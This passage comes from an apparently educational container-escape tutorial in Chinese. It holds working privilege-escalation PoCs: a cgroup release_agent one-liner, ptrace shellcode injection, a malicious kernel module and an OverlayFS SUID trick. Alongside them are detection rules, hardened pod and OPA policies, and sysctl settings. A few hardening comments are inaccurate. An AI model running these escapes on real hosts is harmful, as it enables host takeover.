回顾一下，OverlayFS 是容器镜像的默认存储驱动，通过"叠加" lowerdir（只读镜像层）和 upperdir（可写层）实现分层文件系统。当容器对 lower 层文件进行写操作时，OverlayFS 会触发 copy-up机制，将文件从 lower 复制到 upper。而**CVE-2023-0386 的根因在于copy-up 操作在复制文件时未检查文件的 SUID 位和 UID/GID 映射。这导致一个位于 lower 层（如 FUSE 挂载）的 SUID-root 二进制，被 copy-up 到 upper 层后，依然保留 SUID 位，且其属主被映射为宿主机真实 root**

攻击者借此"走私"一个 SUID root 二进制到宿主机文件系统，随后在宿主机上执行它即可提权

```
   攻击链：
   ┌──────────────┐   1. FUSE 挂载含 SUID-root 二进制（lower）
   │  FUSE 源     │ ─────────────────────────────────────────┐
   │  suid x.c    │                                          │
   └──────────────┘                                          ▼
                      2. unshare user+mount NS           ┌────────┐
                      3. mount overlay(lower=FUSE)       │ lower  │ SUID root
                      4. touch 触发 copy-up              └───┬────┘
                                                          copy-up（不检查映射）
                                                              ▼
                                                          ┌────────┐
                                                          │ upper  │ SUID root
                                                          │  保留  │ → 宿主真实 root
                                                          └────────┘
                      5. exit NS → 文件留在宿主机可见的 upper
                      6. 宿主机执行该 SUID 二进制 → root
```

todo

2、补丁分析

漏洞补丁在 `ovl_copy_up_one()` 中增加了 `kuid_has_mapping()` 检查，`copy-up` 时验证源文件的 kuid/kgid 是否在目标 mount 的 user namespace 中有映射。若无映射（如 FUSE 中的全局 root uid），则拒绝 copy-up 或剥离 SUID 位

```c
// 补丁核心逻辑（简）
static int ovl_copy_up_one(struct dentry *parent, ...) {
    ...
    // 新增：检查 UID/GID 映射
    if (!kuid_has_mapping(&mnt->mnt_sb->s_user_ns, stat.uid) ||
        !kgid_has_mapping(&mnt->mnt_sb->s_user_ns, stat.gid)) {
        // 拒绝保留 SUID/SGID
        stat.mode &= ~(S_ISUID | S_ISGID);
    }
    ...
}
```

3、PoC

**步骤 1：FUSE 伪装 SUID 二进制**

```c
// fuse_suid.c —— FUSE 文件系统返回一个 SUID-root 二进制
#define FUSE_USE_VERSION 31
#include <fuse3/fuse.h>
#include <string.h>
#include <sys/stat.h>

static const char *suid_binary =
    "\x7f\x45\x4c\x46" /* ELF magic，此处省略完整 shellcode */;

static int myfs_getattr(const char *path, struct stat *st, ...) {
    if (strcmp(path, "/suid") == 0) {
        st->st_mode = S_IFREG | 04755;  // SUID + 0755
        st->st_uid = 0;                 // root
        st->st_size = strlen(suid_binary);
        return 0;
    }
    return -ENOENT;
}
// ... fuse 操作实现省略
```

**步骤 2：触发 copy-up 并执行**

```bash
#!/bin/bash
# CVE-2023-0386 OverlayFS SUID 走私 PoC

# 1. 启动 FUSE 文件系统，提供 SUID-root 二进制
./fuse_suid /tmp/fuse_lower &

# 2. 在 user+mount namespace 中挂载 overlay
unshare -UrM bash -c '
  mkdir /tmp/overlay/{upper,work,mnt}
  mount -t overlay overlay \
    -o lowerdir=/tmp/fuse_lower,upperdir=/tmp/overlay/upper,workdir=/tmp/overlay/work \
    /tmp/overlay/mnt

  # 3. touch 触发 copy-up（FUSE 的 SUID 二进制被复制到 upper）
  touch /tmp/overlay/mnt/suid
'

# 4. 退出 namespace 后，upper 中的 suid 仍为 SUID-root
ls -la /tmp/overlay/upper/suid
# -rwsr-xr-x 1 root root ... /tmp/overlay/upper/suid

# 5. 在宿主机上以普通用户执行 → 提权到 root
/tmp/overlay/upper/suid
```

SUID 提权二进制代码如下：

```c
// suid_root.c —— 编译后设置 SUID 位
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    // SUID 程序以文件属主身份执行 → root
    if (setuid(0) || setgid(0)) {
        perror("setuid");
        return 1;
    }
    printf("[+] now root: uid=%d euid=%d\n", getuid(), geteuid());
    system("/bin/sh");
    return 0;
}
```

4、检测规则

todo

5、防御

| 防御措施| 	说明| 
| :-----| :---- |
| 升级内核至 6.2+	| 合入 kuid_has_mapping 检查| 
| 禁用 user namespace| 	user.max_user_namespaces=0，阻断 unshare 挂载 overlay| 
| 限制 FUSE	seccomp/AppArmor|  禁止容器内 FUSE 挂载| 
| 监控 SUID 创建	| auditd 监控 overlay 目录中 SUID 位变更| 

####    技术六：内核 Capabilities 滥用

1、原理

Linux capabilities 将传统 root 权限拆分为数十个细粒度权限位。容器通常以 root 运行，但通过"丢弃"部分 capabilities 来降权。然而，部分单个 capability 本身就足以等同宿主机 root，一旦容器保留了这些危险 capability，逃逸门槛骤降

capabilities 是内核级概念，不受容器命名空间约束：拥有 `CAP_SYS_ADMIN` 的容器进程对内核而言就是"在当前 userns 内的特权进程"

| Capability| 	危险能力| 	逃逸利用| 
| :-----| :---- | :---- |
| CAP_SYS_ADMIN| 	"新 root"，可挂载、改 cgroup、ioctrl| 	几乎所有上述技术的前置条件| 
| CAP_SYS_MODULE| 	加载/卸载内核模块| 	insmod 恶意 .ko，内核态任意代码| 
| CAP_SYS_PTRACE| 	ptrace 任意进程| 	进程注入、读取宿主进程内存| 
| CAP_SYS_RAWIO| 	原始 I/O 访问| 	直接读写 /dev/mem、磁盘设备| 
| CAP_DAC_READ_SEARCH| 	绕过文件读权限检查| 	读取宿主机任意文件| 
| CAP_NET_ADMIN	| 网络配置| 	修改路由、创建网卡、ARP 欺骗| 

2、PoC：三种典型滥用

**1. CAP_SYS_ADMIN → cgroup 逃逸**

即技术一的后半段（无需 unshare，直接有权限）：

```bash
# 容器以 --cap-add SYS_ADMIN 启动
mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp
mkdir /tmp/cgrp/x && echo 1 > /tmp/cgrp/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > /tmp/cgrp/x/release_agent
echo -e '#!/bin/sh\nchmod 4777 /bin/bash' > /cmd
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs && sleep 1"
```

**2. CAP_SYS_PTRACE → 进程注入**

需配合 `hostPID` 看到宿主机进程：

```c
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/user.h>
#include <stdio.h>
#include <string.h>

// 经典 shellcode：execve("/bin/sh")
char shellcode[] =
    "\x48\x31\xff\x48\x31\xf6\x48\x31\xd2\x48\x31\xc0"
    "\x50\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53"
    "\x48\x89\xe7\xb0\x3b\x0f\x05";

int main(int argc, char *argv[]) {
    pid_t target = atoi(argv[1]);  // 宿主机进程 PID

    // 1. 附加到目标进程
    if (ptrace(PTRACE_ATTACH, target, NULL, NULL) < 0) {
        perror("PTRACE_ATTACH"); return 1;
    }
    waitpid(target, NULL, 0);

    // 2. 获取寄存器
    struct user_regs_struct regs;
    ptrace(PTRACE_GETREGS, target, NULL, &regs);

    // 3. 逐字注入 shellcode 到 RIP 处
    long *src = (long *)shellcode;
    for (int i = 0; i < sizeof(shellcode) / sizeof(long); i++) {
        ptrace(PTRACE_POKETEXT, target,
               regs.rip + i * sizeof(long), src[i]);
    }

    // 4. 恢复执行，目标进程以宿主身份跑 shellcode
    ptrace(PTRACE_CONT, target, NULL, NULL);

    // 5. 分离
    ptrace(PTRACE_DETACH, target, NULL, NULL);
    return 0;
}
```

**3. CAP_SYS_MODULE → 加载内核模块**

```bash
# 准备一个恶意内核模块 init_module 会调用 run_cmd
cat > rootkit.c <<'EOF'
#include <linux/module.h>
#include <linux/kmod.h>
static int __init rootkit_init(void) {
    char *argv[] = {"/bin/sh", "-c", "chmod 4777 /bin/bash", NULL};
    char *envp[] = {"PATH=/usr/bin", NULL};
    call_usermodehelper(argv[0], argv, envp, UMH_WAIT_PROC);
    return 0;
}
module_init(rootkit_init);
MODULE_LICENSE("GPL");
EOF

# 编译并加载（CAP_SYS_MODULE 直接 insmod）
make -C /lib/modules/$(uname -r)/build M=$(pwd) modules
insmod rootkit.ko
# /bin/bash 现已 SUID root
```

3、检测规则

```yaml
- rule: Suspicious Capability Usage in Container
  desc: 检测容器内 ptrace/insmod/cgroup 挂载等危险操作
  condition: >
    container.id != host and
    (proc.name=insmod or
     proc.name in (strace, gdb, ltrace) or
     (open_write and fd.name contains "cgroup.procs"))
  output: >
    Dangerous capability usage
    (container=%container.id proc=%proc.name
    cmdline=%proc.cmdline)
  priority: CRITICAL
  tags: [container, escape, capabilities]
```

4、防御

| 防御措施 | 说明|
| :-----| :---- |
| --cap-drop ALL	| 丢弃所有 capabilities，按需 --cap-add 极少项| 
| K8s PSS restricted| 	Pod Security Standards restricted 策略禁止多数 cap| 
| seccomp 默认 profile	| 限制 ptrace/module 相关系统调用| 
| 审计 SUID/SGID| 	定期扫描容器内新增的 SUID 二进制| 

####    小结


| 技术|  CVE|  根因| 	前提条件| 	影响内核版本| 	是否需要特权| 
| :-----| :---- | :---- |:---- |:---- |:---- |
| Cgroup release_agent| 	CVE-2022-0492| 	权限检查用 ns_capable 未限定 init_user_ns| 	user namespace 可用 + cgroup v1	| < 5.17	| 否（unshare 即可）| 
| Namespace 切换| 	—| 	setns 合法机制被滥用| 	hostPID / CAP_SYS_ADMIN / 可访问 /proc/pid/ns	| 全版本	| 视场景而定| 
| procfs/sysfs 滥用| 	—| 	内核 helper 不感知 NS 隔离| 	可写 /proc/sys（CAP_SYS_ADMIN 或特权）	| 全版本	| 是（需写 /proc/sys）| 
| Dirty Pipe| 	CVE-2022-0847| 	splice 未清除 PIPE_BUF_FLAG_CAN_MERGE| 	可读目标文件	| 5.8 ~ 5.16.10	| 否（普通权限）| 
| OverlayFS copy-up| 	CVE-2023-0386| 	copy-up 未检查 kuid 映射，走私 SUID| 	user namespace + FUSE	| < 6.2	| 否（unshare + FUSE）| 
| Capabilities 滥用| 	—	| 单个 cap 等同 root| 	容器保留危险 cap	| 全版本	| 视 cap 而定| 



##  0x  综合防御架构
容器逃逸防御是一个纵深体系

#### K8s 最小权限 Pod 配置示例

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: hardened-app
  labels:
    app: hardened-app
spec:
  # 1. 强制非 root 运行
  securityContext:
    runAsNonRoot: true
    runAsUser: 10001
    runAsGroup: 10001
    fsGroup: 10001
    seccompProfile:
      type: RuntimeDefault          # 启用默认 seccomp profile
  containers:
  - name: app
    image: myapp:1.0
    # 2. 容器级安全加固
    securityContext:
      allowPrivilegeEscalation: false   # 禁止 SUID 提权
      privileged: false                  # 非特权
      readOnlyRootFilesystem: true       # 根文件系统只读
      runAsNonRoot: true
      capabilities:
        drop:                            # 丢弃所有 capabilities
          - ALL
        # add: []                        # 仅按需添加，原则上留空
    # 3. 资源与挂载最小化
    resources:
      limits:
        memory: "256Mi"
        cpu: "500m"
    volumeMounts:
    - name: tmp
      mountPath: /tmp
  volumes:
  - name: tmp
    emptyDir: {}                          # 可写临时目录
  # 4. 禁止 host 命名空间共享
  hostPID: false
  hostIPC: false
  hostNetwork: false
```

2. OPA Gatekeeper 策略（阻止特权 Pod）

```yaml
apiVersion: templates.gatekeeper.sh/v1
kind: ConstraintTemplate
metadata:
  name: k8sdisallowprivileged
spec:
  crd:
    spec:
      names:
        kind: K8sDisallowPrivileged
  targets:
  - target: admission.k8s.gatekeeper.sh
    rego: |
      package k8sdisallowprivileged

      violation[{"msg": msg}] {
        container := input.review.object.spec.containers[_]
        container.securityContext.privileged == true
        msg := sprintf("容器 %v 禁止使用 privileged: true", [container.name])
      }

      violation[{"msg": msg}] {
        container := input.review.object.spec.containers[_]
        cap := container.securityContext.capabilities.add[_]
        cap == "SYS_ADMIN"
        msg := sprintf("容器 %v 禁止添加 CAP_SYS_ADMIN", [container.name])
      }

      violation[{"msg": msg}] {
        input.review.object.spec.hostPID == true
        msg := "禁止使用 hostPID"
      }
---
apiVersion: constraints.gatekeeper.sh/v1beta1
kind: K8sDisallowPrivileged
metadata:
  name: no-privileged-pods
spec:
  match:
    kinds:
    - apiGroups: [""]
      kinds: ["Pod"]
    excludedNamespaces: ["kube-system"]
```

####    防御视图

```text
   应用层    ┌─────────────────────────────────────────┐
            │ OPA Gatekeeper / Kyverno 准入控制         │
            │ Pod Security Standards (restricted)       │
            ├─────────────────────────────────────────┤
   容器层    │ runAsNonRoot / readOnlyRootFS            │
            │ seccomp RuntimeDefault / 自定义 profile    │
            │ cap-drop ALL / AppArmor / SELinux         │
            ├─────────────────────────────────────────┤
   内核层    │ 及时升级内核 / 禁用 user namespace        │
            │ cgroup v2 / 模块签名 / lockdown           │
            ├─────────────────────────────────────────┤
   运行时    │ Falco / Datadog CWS / Elastic Security   │
   检测      │ auditd / eBPF 行为基线告警                │
            ├─────────────────────────────────────────┤
   主机层    │ 内核加固(grsec/KSPP) / 最小化宿主进程     │
            │ EDR / 文件完整性监控                       │
            └─────────────────────────────────────────┘
```

####    关键内核参数加固

```bash
# /etc/sysctl.d/99-container-hardening.conf

# 禁用 user namespace（阻断 unshare 逃逸路径，按需评估业务影响）
user.max_user_namespaces = 0

# 禁止非签名内核模块加载（阻断 CAP_SYS_MODULE）
kernel.modules_disabled = 1    # 注意：设置后不可逆，需重启恢复

# 限制 ptrace（阻断 CAP_SYS_PTRACE 进程注入）
kernel.yama.ptrace_scope = 3   # 仅允许 ptrace 自身或 root（0=全部/1=受限/2=仅admin/3=禁止）

# 禁止核心转储 helper（缓解 core_pattern，治标）
# fs.suid_dumpable = 0         # SUID 程序不产生 core（默认已是 0）

# 启用内核 lockdown（限制 root 滥用 /dev/mem 等）
# 需内核编译 CONFIG_LOCKDOWN_LSM
````

##  0x0  参考
-   [实战化场景下的容器安全攻防之道](https://www.anquanke.com/post/id/275119)
-   [攻防演练1](https://mp.weixin.qq.com/mp/appmsgalbum?__biz=MzUyOTkwNTQ5Mg==&action=getalbum&album_id=2402310012158509057&token=1223498164&lang=zh_CN#wechat_redirect)
-   [攻防演练2](https://mp.weixin.qq.com/mp/appmsgalbum?__biz=MzAwNDE4Mzc1NA==&action=getalbum&album_id=2415440301549993986#wechat_redirect)
-   [Docker逃逸技术](https://xz.aliyun.com/news/12944)
-   [红蓝对抗中的云原生漏洞挖掘及利用实录](https://mp.weixin.qq.com/s/Aq8RrH34PTkmF8lKzdY38g)
-   [Docker SYS_ADMIN 容器逃逸原理解析](https://www.freebuf.com/vuls/264843.html)